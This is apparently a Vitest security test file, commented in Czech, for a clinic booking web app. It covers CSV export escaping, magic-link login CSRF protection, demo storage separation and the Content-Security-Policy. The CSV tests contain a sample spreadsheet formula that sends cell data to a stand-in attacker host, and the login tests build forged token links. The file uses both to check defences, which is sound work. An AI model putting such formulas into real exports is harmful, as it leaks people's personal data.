import { afterEach, describe, expect, it, vi } from 'vitest';
import type { ClinicState } from '../src/domain/types';
import { csvText, csvUnescape } from '../src/engine/csv';
import { parseCsv, readImportFile, toCsv } from '../src/engine/importer';
import { visitsCsv, type VisitRow } from '../src/engine/visits';
import { appCsp, connectOrigins, securityMetaTags } from '../scripts/csp';

/** Bezpečnost webu: CSV pro Excel, přihlášení odkazem (login CSRF), úložiště testovací verze, CSP. */

const fs = (await import(/* @vite-ignore */ 'node:' + 'fs')) as { readFileSync(path: URL, encoding: 'utf8'): string };
const file = (path: string): string => fs.readFileSync(new URL(path, import.meta.url), 'utf8');

afterEach(() => {
  vi.unstubAllGlobals();
  vi.doUnmock('../src/api/config');
});

/* ------------------------------------------------------------------ */
/* CSV / formula injection                                             */
/* ------------------------------------------------------------------ */

describe('CSV pro Excel – text nesmí být vzorec', () => {
  const evil = '=HYPERLINK("https://attacker.example/?d="&D2&E2,"Detail")';

  it('csvText: = + - @ tabulátor a CR na začátku dostanou apostrof, čísla zůstanou čísly', () => {
    expect(csvText(evil)).toBe(`'${evil}`);
    expect(['+420 777 123 456', '-1+2', '@SUM(1)', '\tx', '\rx'].map(csvText)).toEqual(["'+420 777 123 456", "'-1+2", "'@SUM(1)", "'\tx", "'\rx"]);
    expect(['Jana', 'a=b', '', ' =x', "'quoted"].map(csvText)).toEqual(['Jana', 'a=b', '', ' =x', "'quoted"]);
    expect([-150, 0, 1190].map(csvText)).toEqual(['-150', '0', '1190']);
    expect(csvUnescape("'+420 777 123 456")).toBe('+420 777 123 456');
    expect(csvUnescape("'Neutral")).toBe("'Neutral");
  });

  it('toCsv (export klientů, rezervací, plateb…) i export vstupů', () => {
    const csv = toCsv([
      ['Jméno', 'Telefon', 'Částka'],
      [evil, '+420 777 123 456', -150],
      ['@SUM(1)', '\rCR', 1190],
    ]);
    const lines = csv.split('\r\n');
    expect(lines[1]).toBe(`"'=HYPERLINK(""https://attacker.example/?d=""&D2&E2,""Detail"")";'+420 777 123 456;-150`);
    expect(lines[2]).toBe(`'@SUM(1);"'\rCR";1190`);
    // kromě čísel žádná buňka nezačíná znakem vzorce (ani v uvozovkách)
    for (const r of parseCsv(csv).records) for (const c of r.cells) if (!/^-?\d+$/.test(c)) expect(c).not.toMatch(/^[=+\-@\t\r]/);

    const s = { services: [{ id: 'svc', name: '+Masáž' }] } as unknown as ClinicState;
    const row = {
      booking: { id: 'b1', start: '2026-11-02T09:00', end: '2026-11-02T10:00', clientId: 'c1', therapistId: 't1', serviceId: 'svc' },
      status: 'planned',
      info: { label: 'Jednorázově', payState: 'paid', detail: '-sleva', amount: -10 },
    } as unknown as VisitRow;
    const visits = visitsCsv(s, [row], { client: () => evil, therapist: () => '@t' });
    expect(visits.split('\r\n')[1]).toBe(`02.11.2026;09:00;"'=HYPERLINK(""https://attacker.example/?d=""&D2&E2,""Detail"")";'+Masáž;'@t;Plánovaný;Jednorázově;Zaplaceno;'-sleva;-10`);
  });

  it('import vrátí text bez ochranného apostrofu (export → import i šablona)', () => {
    const csv = toCsv([
      ['Jméno', 'Příjmení', 'E-mail', 'Telefon'],
      ['Jana', 'Nováková', 'jana@example.cz', '+420 777 123 456'],
    ]);
    expect(csv).toContain(";'+420 777 123 456");
    expect(readImportFile('clients', csv).rows[0]).toMatchObject({ firstName: 'Jana', phone: '+420 777 123 456' });
  });
});

/* ------------------------------------------------------------------ */
/* Přihlášení odkazem z e-mailu (#access_token) – login CSRF            */
/* ------------------------------------------------------------------ */

type AuthModule = typeof import('../src/api/auth');

const b64url = (o: object): string => btoa(JSON.stringify(o)).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');
const jwt = (email: string): string => `${b64url({ alg: 'HS256', typ: 'JWT' })}.${b64url({ sub: 'u-' + email, email })}.podpis`;
const link = (email: string, path = '/pohyb'): string => `https://bookacek.cz${path}#access_token=${jwt(email)}&refresh_token=R-${email}&expires_in=3600&token_type=bearer&type=magiclink`;
const session = (email: string): string => JSON.stringify({ accessToken: jwt(email), refreshToken: 'R0', expiresAt: Date.now() + 3600_000, email, provider: 'supabase' });
const marker = (email: string, ageMs = 60_000): string => JSON.stringify({ email, at: Date.now() - ageMs });

/** Prohlížeč na adrese s úložištěm (localStorage, location, history). */
function browser(url: string, stored: Record<string, string> = {}): { data: Map<string, string>; url: () => string } {
  const data = new Map(Object.entries(stored));
  let href = url;
  const u = (): URL => new URL(href);
  vi.stubGlobal('localStorage', {
    getItem: (k: string) => data.get(k) ?? null,
    setItem: (k: string, v: string) => void data.set(k, v),
    removeItem: (k: string) => void data.delete(k),
  });
  vi.stubGlobal('location', {
    get hash() {
      return u().hash;
    },
    get pathname() {
      return u().pathname;
    },
    get search() {
      return u().search;
    },
    get origin() {
      return u().origin;
    },
    get protocol() {
      return u().protocol;
    },
    get host() {
      return u().host;
    },
  });
  vi.stubGlobal('history', { state: null, replaceState: (_s: unknown, _t: string, next: string) => void (href = new URL(next, href).href) });
  return { data, url: () => href };
}

/**
 * Načte api/auth.ts znovu (jako nové otevření stránky) v ostrém provozu, nebo v testovací verzi.
 * Režim jde do api/config.ts přes mock – Vite v testech nahrazuje import.meta.env napevno (vi.stubEnv ho nemění).
 */
async function openPage(mode: 'server' | 'demo', supabaseUrl = ''): Promise<AuthModule> {
  vi.resetModules();
  vi.doMock('../src/api/config', async (importOriginal) => {
    const real = await importOriginal<typeof import('../src/api/config')>();
    const serverMode = mode === 'server';
    return {
      ...real,
      SERVER_MODE: serverMode,
      SUPABASE_URL: supabaseUrl,
      SUPABASE_ANON_KEY: supabaseUrl ? 'anon' : '',
      storageKey: (name: string) => real.storagePrefix(serverMode) + name,
    };
  });
  return import('../src/api/auth');
}

describe('přihlašovací odkaz z e-mailu', () => {
  it('cizí odkaz se bez potvrzení nepřevezme; po potvrzení ano (odkaz z konzole platformy jedním kliknutím)', async () => {
    const b = browser(link('utocnik@example.com'));
    const auth = await openPage('server');
    expect(auth.getAuth()).toBeNull();
    expect(b.data.has('pohyb.auth.v1')).toBe(false);
    expect(auth.pendingRedirectLogin()).toEqual({ email: 'utocnik@example.com', current: null });
    expect(b.url()).toBe('https://bookacek.cz/pohyb');
    auth.confirmRedirectLogin();
    expect(auth.getAuth()).toMatchObject({ email: 'utocnik@example.com', refreshToken: 'R-utocnik@example.com' });
    expect(JSON.parse(b.data.get('pohyb.auth.v1') ?? '{}')).toMatchObject({ email: 'utocnik@example.com' });
    expect(auth.pendingRedirectLogin()).toBeNull();
  });

  it('odkaz nepřepne přihlášený účet; Zrušit ponechá dosavadní přihlášení', async () => {
    const b = browser(link('utocnik@example.com'), { 'pohyb.auth.v1': session('obet@example.com') });
    const auth = await openPage('server');
    expect(auth.getAuth()?.email).toBe('obet@example.com');
    expect(auth.pendingRedirectLogin()).toEqual({ email: 'utocnik@example.com', current: 'obet@example.com' });
    const notified = vi.fn();
    auth.subscribeAuth(notified);
    auth.cancelRedirectLogin();
    expect(notified).toHaveBeenCalledOnce();
    expect(auth.pendingRedirectLogin()).toBeNull();
    expect(auth.getAuth()?.email).toBe('obet@example.com');
    expect(JSON.parse(b.data.get('pohyb.auth.v1') ?? '{}')).toMatchObject({ email: 'obet@example.com', refreshToken: 'R0' });
  });

  it('odkaz z žádosti tohoto prohlížeče (do 24 h, stejný e-mail) se převezme hned a značka zmizí', async () => {
    const b = browser(link('jana@example.cz'), { 'pohyb.auth.pending.v1': marker('jana@example.cz') });
    const auth = await openPage('server');
    expect(auth.getAuth()).toMatchObject({ email: 'jana@example.cz', provider: 'supabase' });
    expect(auth.pendingRedirectLogin()).toBeNull();
    expect(b.data.has('pohyb.auth.pending.v1')).toBe(false);
    expect(b.url()).toBe('https://bookacek.cz/pohyb');
  });

  it('starší než 24 h, jiný e-mail nebo jiný přihlášený účet → potvrzení', async () => {
    let b = browser(link('jana@example.cz'), { 'pohyb.auth.pending.v1': marker('jana@example.cz', 25 * 3600_000) });
    let auth = await openPage('server');
    expect(auth.getAuth()).toBeNull();
    expect(auth.pendingRedirectLogin()?.email).toBe('jana@example.cz');
    expect(b.data.has('pohyb.auth.pending.v1')).toBe(false);

    b = browser(link('jana@example.cz'), { 'pohyb.auth.pending.v1': marker('petr@example.cz') });
    auth = await openPage('server');
    expect(auth.getAuth()).toBeNull();
    expect(auth.pendingRedirectLogin()?.email).toBe('jana@example.cz');
    // žádost o jiný e-mail zůstává pro jeho vlastní odkaz
    expect(b.data.has('pohyb.auth.pending.v1')).toBe(true);

    b = browser(link('jana@example.cz'), { 'pohyb.auth.pending.v1': marker('jana@example.cz'), 'pohyb.auth.v1': session('petr@example.cz') });
    auth = await openPage('server');
    expect(auth.getAuth()?.email).toBe('petr@example.cz');
    expect(auth.pendingRedirectLogin()).toEqual({ email: 'jana@example.cz', current: 'petr@example.cz' });
    auth.confirmRedirectLogin();
    expect(auth.getAuth()?.email).toBe('jana@example.cz');
    expect(b.data.has('pohyb.auth.pending.v1')).toBe(false);
  });

  it('requestCode si žádost zapamatuje (odkaz pak projde bez ptaní), odhlášení ji zapomene', async () => {
    const calls: string[] = [];
    vi.stubGlobal('fetch', async (url: string) => {
      calls.push(url);
      return new Response('{}', { status: 200 });
    });
    const b = browser('https://bookacek.cz/pohyb');
    let auth = await openPage('server', 'https://projekt.supabase.co');
    await auth.requestCode('  Jana@Example.CZ ');
    expect(calls[0]).toBe('https://projekt.supabase.co/auth/v1/otp?redirect_to=https%3A%2F%2Fbookacek.cz%2Fpohyb');
    expect(JSON.parse(b.data.get('pohyb.auth.pending.v1') ?? '{}')).toMatchObject({ email: 'jana@example.cz' });

    // klik na odkaz z e-mailu ve stejném prohlížeči = nové otevření stránky
    const next = browser(link('jana@example.cz'), Object.fromEntries(b.data));
    auth = await openPage('server', 'https://projekt.supabase.co');
    expect(auth.getAuth()?.email).toBe('jana@example.cz');
    expect(auth.pendingRedirectLogin()).toBeNull();

    await auth.requestCode('jana@example.cz');
    await auth.signOut();
    expect(next.data.has('pohyb.auth.pending.v1')).toBe(false);
    expect(next.data.has('pohyb.auth.v1')).toBe(false);
  });

  it('přihlášení zapsané jinou stránkou webu (pohyb.auth.v1, tvar StoredAuth) aplikace převezme beze změny', async () => {
    const stored = session('jana@example.cz');
    browser('https://bookacek.cz/prihlaseni', { 'pohyb.auth.v1': stored });
    const auth = await openPage('server');
    expect(auth.getAuth()).toEqual(JSON.parse(stored));
    expect(auth.pendingRedirectLogin()).toBeNull();
  });

  it('testovací verze tokeny v adrese ignoruje a ostré přihlášení nečte', async () => {
    const url = link('utocnik@example.com', '/demo/');
    const b = browser(url, { 'pohyb.auth.v1': session('obet@example.com') });
    const auth = await openPage('demo');
    expect(auth.getAuth()).toBeNull();
    expect(auth.pendingRedirectLogin()).toBeNull();
    expect(b.url()).toBe(url);
    expect([...b.data.keys()]).toEqual(['pohyb.auth.v1']);
  });

  it('klíče úložiště: ostrý provoz beze změny, testovací verze s vlastní předponou', async () => {
    vi.resetModules();
    const config = await import('../src/api/config');
    expect(config.storagePrefix(true) + 'session.v1').toBe('pohyb.session.v1');
    expect(config.storagePrefix(false) + 'session.v1').toBe('pohyb-demo.session.v1');
    // testy běží jako testovací verze (bez VITE_BACKEND=server)
    expect(config.SERVER_MODE).toBe(false);
    expect(config.storageKey('session.v1')).toBe('pohyb-demo.session.v1');
  });
});

/* ------------------------------------------------------------------ */
/* CSP, právní stránky, písmo                                         */
/* ------------------------------------------------------------------ */

describe('Content-Security-Policy', () => {
  it('ostrá aplikace: skripty jen z webu, síť jen na web a adresu projektu z VITE_*', () => {
    const env = { VITE_API_URL: 'https://projekt.supabase.co/functions/v1/api', VITE_SUPABASE_URL: 'https://projekt.supabase.co/' };
    expect(connectOrigins(env)).toEqual(['https://projekt.supabase.co']);
    const csp = appCsp(env);
    expect(csp.split('; ')).toEqual([
      "default-src 'none'",
      "script-src 'self'",
      "style-src 'self' 'unsafe-inline'",
      "img-src 'self' data:",
      "font-src 'self'",
      "connect-src 'self' https://projekt.supabase.co",
      "manifest-src 'self'",
      "worker-src 'none'",
      "frame-src 'none'",
      "object-src 'none'",
      "base-uri 'none'",
      "form-action 'self'",
    ]);
    expect(appCsp({ VITE_API_URL: '/api' })).toContain("connect-src 'self';");
    expect(() => appCsp({ VITE_API_URL: 'projekt.supabase.co' })).toThrow(/VITE_API_URL/);
    expect(securityMetaTags(env)).toBe(`<meta http-equiv="Content-Security-Policy" content="${csp}">\n<meta name="referrer" content="strict-origin-when-cross-origin">`);
  });

  it('právní stránky mají CSP bez skriptů; nikde Google Fonts', () => {
    const legal = file('../scripts/build-legal.mjs');
    expect(legal).toContain(`<meta http-equiv="Content-Security-Policy" content="default-src 'none'; style-src 'unsafe-inline'; img-src 'self' data:; base-uri 'none'; form-action 'none'">`);
    expect(file('../index.html')).not.toMatch(/googleapis|gstatic/);
    const fonts = file('../src/styles/fonts-inline.css');
    expect(fonts).not.toMatch(/https?:/);
    expect(fonts.match(/url\(/g)).toHaveLength(8);
    expect(fonts).not.toMatch(/\.woff\)/);
  });
});
